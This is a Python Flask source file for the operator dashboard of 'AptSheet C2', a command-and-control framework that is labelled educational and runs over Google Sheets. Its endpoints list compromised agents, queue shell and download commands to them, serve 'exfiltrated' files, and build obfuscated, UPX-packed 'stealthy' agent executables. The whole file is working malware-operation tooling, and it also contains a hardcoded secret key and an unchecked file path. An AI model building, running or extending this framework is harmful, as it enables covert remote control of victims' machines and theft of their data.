#!/usr/bin/env python3
"""
Web UI Dashboard for AptSheet C2
Flask-based web interface for managing agents

Developed by Maria
"""
from pathlib import Path
import sys
_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

try:
    from flask import Flask, render_template, jsonify, request, send_file
    FLASK_AVAILABLE = True
except ImportError:
    FLASK_AVAILABLE = False
    print("[!] Flask not installed: pip install Flask")
    sys.exit(1)

from common.config import MASTER_SHEET_ID, C2_CREDENTIALS
from common.utils import get_timestamp, generate_task_id
from common.sheet_manager import MasterSheetManager
from server.agent_session import AgentSession
from server.file_reconstructor import FileReconstructor

# Initialize Flask app
app = Flask(__name__,
            template_folder='templates',
            static_folder='static')
app.config['SECRET_KEY'] = 'aptsheet-demo-key-change-in-production'

# Initialize C2 components
master_manager = MasterSheetManager(C2_CREDENTIALS, MASTER_SHEET_ID)
file_reconstructor = FileReconstructor()


@app.route('/')
def index():
    """Main dashboard"""
    return render_template('dashboard.html')


@app.route('/api/agents')
def api_agents():
    """Get list of all agents"""
    try:
        agents = master_manager.get_all_agents()
        return jsonify({
            'success': True,
            'agents': agents,
            'count': len(agents)
        })
    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/agent/<agent_id>')
def api_agent_detail(agent_id):
    """Get detailed info for specific agent"""
    try:
        agents = master_manager.get_all_agents()
        agent = None

        for a in agents:
            if a.get('Agent_ID', '').startswith(agent_id):
                agent = a
                break

        if not agent:
            return jsonify({
                'success': False,
                'error': 'Agent not found'
            }), 404

        # Create session to get additional data
        session = AgentSession(
            agent_id=agent.get('Agent_ID'),
            sheet_id=agent.get('Sheet_ID'),
            hostname=agent.get('Hostname'),
            os_info=agent.get('OS'),
            first_seen=agent.get('First_Seen')
        )

        # Get heartbeats
        heartbeats = session.get_heartbeats(10)

        # Get tasks
        tasks = session.get_all_tasks()

        return jsonify({
            'success': True,
            'agent': agent,
            'heartbeats': heartbeats,
            'tasks': tasks
        })

    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/task/create', methods=['POST'])
def api_create_task():
    """Create new task for agent"""
    try:
        data = request.json
        agent_id = data.get('agent_id')
        command = data.get('command')
        args = data.get('args', '')

        if not agent_id or not command:
            return jsonify({
                'success': False,
                'error': 'Missing agent_id or command'
            }), 400

        # Find agent
        agents = master_manager.get_all_agents()
        agent = None

        for a in agents:
            if a.get('Agent_ID', '').startswith(agent_id):
                agent = a
                break

        if not agent:
            return jsonify({
                'success': False,
                'error': 'Agent not found'
            }), 404

        # Create session and task
        session = AgentSession(
            agent_id=agent.get('Agent_ID'),
            sheet_id=agent.get('Sheet_ID'),
            hostname=agent.get('Hostname'),
            os_info=agent.get('OS'),
            first_seen=agent.get('First_Seen')
        )

        task_id = generate_task_id()
        timestamp = get_timestamp()
        session.create_task(task_id, command, args, timestamp)

        return jsonify({
            'success': True,
            'task_id': task_id,
            'message': f'Task created for {agent.get("Hostname")}'
        })

    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/files')
def api_files():
    """Get list of reconstructed files"""
    try:
        files = file_reconstructor.list_reconstructed_files()
        return jsonify({
            'success': True,
            'files': files,
            'count': len(files)
        })
    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/files/<filename>')
def api_download_file(filename):
    """Download reconstructed file"""
    try:
        import os
        from common.config import RECONSTRUCTED_DIR

        file_path = os.path.join(RECONSTRUCTED_DIR, filename)

        if not os.path.exists(file_path):
            return jsonify({
                'success': False,
                'error': 'File not found'
            }), 404

        return send_file(file_path, as_attachment=True)

    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/stats')
def api_stats():
    """Get C2 statistics"""
    try:
        agents = master_manager.get_all_agents()
        files = file_reconstructor.list_reconstructed_files()

        # Count by status
        status_counts = {}
        for agent in agents:
            status = agent.get('Status', 'unknown')
            status_counts[status] = status_counts.get(status, 0) + 1

        # Count by OS
        os_counts = {}
        for agent in agents:
            os_info = agent.get('OS', 'unknown')
            os_name = os_info.split()[0] if os_info else 'unknown'
            os_counts[os_name] = os_counts.get(os_name, 0) + 1

        total_file_size = sum(f['size'] for f in files)

        return jsonify({
            'success': True,
            'stats': {
                'total_agents': len(agents),
                'active_agents': status_counts.get('active', 0),
                'total_files': len(files),
                'total_file_size': total_file_size,
                'status_counts': status_counts,
                'os_counts': os_counts
            }
        })

    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/builder')
def builder_page():
    """Agent builder interface"""
    return render_template('builder.html')


@app.route('/api/build/agent', methods=['POST'])
def api_build_agent():
    """Build agent executable"""
    try:
        from builder.compiler import AgentBuilder, StealthyBuilder

        data = request.json
        platform = data.get('platform', 'current')
        obfuscation = data.get('obfuscation', 2)
        stealth = data.get('stealth', False)
        name = data.get('name', 'agent')

        config = {
            'master_sheet_id': MASTER_SHEET_ID,
            'obfuscation_level': obfuscation,
            'name': name,
            'add_upx': True,
            'stealth_mode': stealth,
        }

        # Choose builder
        builder = StealthyBuilder(config) if stealth else AgentBuilder(config)

        # Build
        result = builder.build(platform=platform)

        if result['success']:
            return jsonify({
                'success': True,
                'build': {
                    'output_file': result['output_file'],
                    'platform': result['platform'],
                    'size_mb': result['size_mb'],
                    'sha256': result['sha256'],
                }
            })
        else:
            return jsonify({
                'success': False,
                'error': result.get('error')
            }), 500

    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/build/list')
def api_list_builds():
    """List built agents"""
    try:
        from pathlib import Path
        import json

        build_dir = Path('build_output/dist')
        builds = []

        if build_dir.exists():
            for file in build_dir.glob('*'):
                if file.is_file() and not file.suffix == '.json':
                    metadata_file = file.with_suffix('.json')

                    if metadata_file.exists():
                        with open(metadata_file, 'r') as f:
                            metadata = json.load(f)
                            builds.append({
                                'filename': file.name,
                                'platform': metadata.get('platform'),
                                'size_mb': metadata.get('size_mb'),
                                'sha256': metadata.get('sha256'),
                                'build_time': metadata.get('build_time'),
                            })

        return jsonify({
            'success': True,
            'builds': builds
        })

    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


@app.route('/api/build/download/<filename>')
def api_download_build(filename):
    """Download built agent"""
    try:
        from pathlib import Path
        build_dir = Path('build_output/dist')
        file_path = build_dir / filename

        if not file_path.exists():
            return jsonify({
                'success': False,
                'error': 'File not found'
            }), 404

        return send_file(file_path, as_attachment=True)

    except Exception as e:
        return jsonify({
            'success': False,
            'error': str(e)
        }), 500


def create_templates():
    """Create HTML templates directory and basic files"""
    templates_dir = Path(__file__).parent / 'templates'
    templates_dir.mkdir(exist_ok=True)

    # Dashboard HTML
    dashboard_html = '''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>AptSheet C2 Dashboard</title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: #1a1a1a; color: #e0e0e0; }
        .header { background: #2d2d2d; padding: 20px; border-bottom: 2px solid #00ff00; }
        .header h1 { color: #00ff00; }
        .container { max-width: 1400px; margin: 0 auto; padding: 20px; }
        .stats { display: grid; grid-template-columns: repeat(auto-fit, minmax(250px, 1fr)); gap: 20px; margin-bottom: 30px; }
        .stat-card { background: #2d2d2d; padding: 20px; border-radius: 8px; border-left: 4px solid #00ff00; }
        .stat-card h3 { color: #888; font-size: 14px; margin-bottom: 10px; }
        .stat-card .value { font-size: 32px; color: #00ff00; font-weight: bold; }
        .section { background: #2d2d2d; padding: 20px; border-radius: 8px; margin-bottom: 20px; }
        .section h2 { color: #00ff00; margin-bottom: 15px; }
        table { width: 100%; border-collapse: collapse; }
        table th { background: #1a1a1a; padding: 12px; text-align: left; color: #00ff00; }
        table td { padding: 12px; border-bottom: 1px solid #1a1a1a; }
        table tr:hover { background: #333; }
        .status-active { color: #00ff00; }
        .status-offline { color: #ff4444; }
        .status-dormant { color: #ffaa00; }
        .btn { background: #00ff00; color: #000; padding: 8px 16px; border: none; border-radius: 4px; cursor: pointer; font-weight: bold; }
        .btn:hover { background: #00cc00; }
        .btn-secondary { background: #555; color: #fff; }
        .btn-secondary:hover { background: #666; }
    </style>
</head>
<body>
    <div class="header">
        <h1>🎯 AptSheet C2 Dashboard</h1>
        <p>Educational C2 Framework via Google Sheets</p>
    </div>

    <div class="container">
        <div class="stats" id="stats"></div>

        <div class="section">
            <h2>Active Agents</h2>
            <table id="agentsTable">
                <thead>
                    <tr>
                        <th>Agent ID</th>
                        <th>Hostname</th>
                        <th>OS</th>
                        <th>Status</th>
                        <th>Last Beacon</th>
                        <th>Actions</th>
                    </tr>
                </thead>
                <tbody id="agentsBody"></tbody>
            </table>
        </div>

        <div class="section">
            <h2>Reconstructed Files</h2>
            <table id="filesTable">
                <thead>
                    <tr>
                        <th>Filename</th>
                        <th>Size</th>
                        <th>Actions</th>
                    </tr>
                </thead>
                <tbody id="filesBody"></tbody>
            </table>
        </div>
    </div>

    <script>
        async function loadStats() {
            const response = await fetch('/api/stats');
            const data = await response.json();
            if (data.success) {
                const stats = data.stats;
                document.getElementById('stats').innerHTML = `
                    <div class="stat-card">
                        <h3>Total Agents</h3>
                        <div class="value">${stats.total_agents}</div>
                    </div>
                    <div class="stat-card">
                        <h3>Active Agents</h3>
                        <div class="value">${stats.active_agents}</div>
                    </div>
                    <div class="stat-card">
                        <h3>Exfiltrated Files</h3>
                        <div class="value">${stats.total_files}</div>
                    </div>
                    <div class="stat-card">
                        <h3>Total Data</h3>
                        <div class="value">${(stats.total_file_size / (1024*1024)).toFixed(2)} MB</div>
                    </div>
                `;
            }
        }

        async function loadAgents() {
            const response = await fetch('/api/agents');
            const data = await response.json();
            if (data.success) {
                const tbody = document.getElementById('agentsBody');
                tbody.innerHTML = data.agents.map(agent => `
                    <tr>
                        <td>${agent.Agent_ID.substring(0, 8)}</td>
                        <td>${agent.Hostname}</td>
                        <td>${agent.OS}</td>
                        <td class="status-${agent.Status}">${agent.Status}</td>
                        <td>${agent.Last_Beacon}</td>
                        <td>
                            <button class="btn" onclick="taskAgent('${agent.Agent_ID}')">Task</button>
                        </td>
                    </tr>
                `).join('');
            }
        }

        async function loadFiles() {
            const response = await fetch('/api/files');
            const data = await response.json();
            if (data.success) {
                const tbody = document.getElementById('filesBody');
                tbody.innerHTML = data.files.map(file => `
                    <tr>
                        <td>${file.filename}</td>
                        <td>${file.size_human}</td>
                        <td>
                            <button class="btn btn-secondary" onclick="downloadFile('${file.filename}')">Download</button>
                        </td>
                    </tr>
                `).join('');
            }
        }

        function taskAgent(agentId) {
            const command = prompt('Enter command (download, shell, sysinfo, ls, pwd):');
            if (!command) return;

            const args = prompt('Enter arguments (optional):') || '';

            fetch('/api/task/create', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ agent_id: agentId, command, args })
            }).then(r => r.json()).then(data => {
                alert(data.success ? `Task created: ${data.task_id}` : `Error: ${data.error}`);
            });
        }

        function downloadFile(filename) {
            window.location.href = `/api/files/${filename}`;
        }

        // Auto-refresh
        setInterval(() => {
            loadStats();
            loadAgents();
            loadFiles();
        }, 10000);

        // Initial load
        loadStats();
        loadAgents();
        loadFiles();
    </script>
</body>
</html>'''

    with open(templates_dir / 'dashboard.html', 'w') as f:
        f.write(dashboard_html)

    print(f"[+] Templates created in {templates_dir}")


def main():
    """Run the web UI"""
    if not FLASK_AVAILABLE:
        return

    print("=" * 60)
    print("    AptSheet C2 Web Dashboard")
    print("=" * 60)

    # Create templates
    create_templates()

    print(f"\n[*] Master Sheet ID: {MASTER_SHEET_ID}")
    print(f"[*] Starting web server on http://127.0.0.1:5000")
    print(f"\n[+] Dashboard: http://127.0.0.1:5000")
    print(f"[+] API Docs:")
    print(f"    GET  /api/agents        - List all agents")
    print(f"    GET  /api/agent/<id>    - Agent details")
    print(f"    POST /api/task/create   - Create task")
    print(f"    GET  /api/files         - List files")
    print(f"    GET  /api/stats         - Statistics")

    print(f"\n⚠️  WARNING: This is a development server")
    print(f"   For production, use: gunicorn -w 4 server.web_ui:app\n")

    app.run(host='127.0.0.1', port=5000, debug=True)


if __name__ == '__main__':
    main()
